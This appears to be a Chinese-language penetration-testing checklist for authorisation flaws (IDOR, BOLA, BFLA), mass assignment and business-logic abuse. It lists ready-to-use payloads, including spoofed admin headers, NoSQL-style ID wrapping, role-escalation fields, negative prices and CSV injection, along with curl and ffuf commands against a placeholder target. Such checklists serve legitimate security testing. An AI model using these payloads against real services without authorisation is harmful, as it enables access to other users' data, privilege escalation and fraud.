# 越权 / IDOR / BOLA / BFLA / 业务逻辑

## 1. 枚举方法
- 注册两个账号 A、B；A 创建资源（订单/地址/文件/工单），记录请求。
- 用 B 的 Cookie/Token 重放 A 的请求的四类：GET/PUT/PATCH/DELETE；同时测试无 Token。
- 响应 200 且返回 A 的数据 = 水平越权（IDOR/BOLA）。
- 普通用户 Token 调管理员接口 200 = 垂直越权（BFLA）。

## 2. 绕过参数形态
- `id=123` → 遍历 `1..1000`；`/api/v1/orders/123` 换 id；嵌套 `/users/1/invoices/9`。
- 类型包装：`id[]=123`、`id[0]=123`、`{"id":{"$ne":null}}`、`"id":"123"`、`123.0`、`1e3`、`-1`、重复 key。
- 方法切换：GET→POST/PUT/PATCH/DELETE；`_method=DELETE`；`X-HTTP-Method-Override: DELETE`。
- 路径变体：`/api/v1` vs `/api/v2`；`..;/`；`%2f`；大小写；尾部 `.json`。
- 请求头：`X-User-Id: 1`、`X-Remote-User: admin`、`X-Forwarded-User: admin`、`X-Tenant-Id`、`X-Org-Id`。
- 参数污染：`?id=1&id=2`（PHP 取后者、Node 取前者/数组）。
- Content-Type 切换：JSON ↔ form ↔ xml（不同中间件校验差异）。
- 批量端点：`/api/batch`、GraphQL alias；`ids=1,2,3`、`id=1,2`。

## 3. 批量赋值（Mass Assignment）
- 在注册/资料更新/订单创建中加字段：`{"role":"admin"}`、`{"isAdmin":true}`、`{"verified":true}`、`{"org":"victim"}`、`{"tier":"enterprise"}`、`{"balance":999999}`。
- 判据：响应或后续 `/me` 返回修改后的字段。

## 4. 业务逻辑
- 数量/价格：`amount=-1`、`price=0`、`quantity=999999`、`discount=100`、优惠券重复使用、并发兑换。
- 状态机：未支付订单直接 `status=paid`；跳过审批步骤；退款后保留商品。
- 导出/导入：CSV 注入（`=cmd`）；导入覆盖他人数据（`id` 字段）。

## 5. 工具与判据
- 本项目：`nv_attack tool=idor args=["http://target/api/users/1","--ids","1,2,3,4","--header","Cookie: sid=...","--json"]`
- 手动：`curl -s -H "Authorization: Bearer <TOKEN_B>" http://target/api/orders/1001`
- 判据：B Token 访问 A 资源 200 且 body 含 A 的标识（email/手机号/订单号）；权限级别不同的接口响应 200。
- 自动化：`ffuf -u http://target/api/users/FUZZ -H "Authorization: Bearer TOKEN_B" -w ids.txt -mc 200,204 -fs <自己响应长度>`
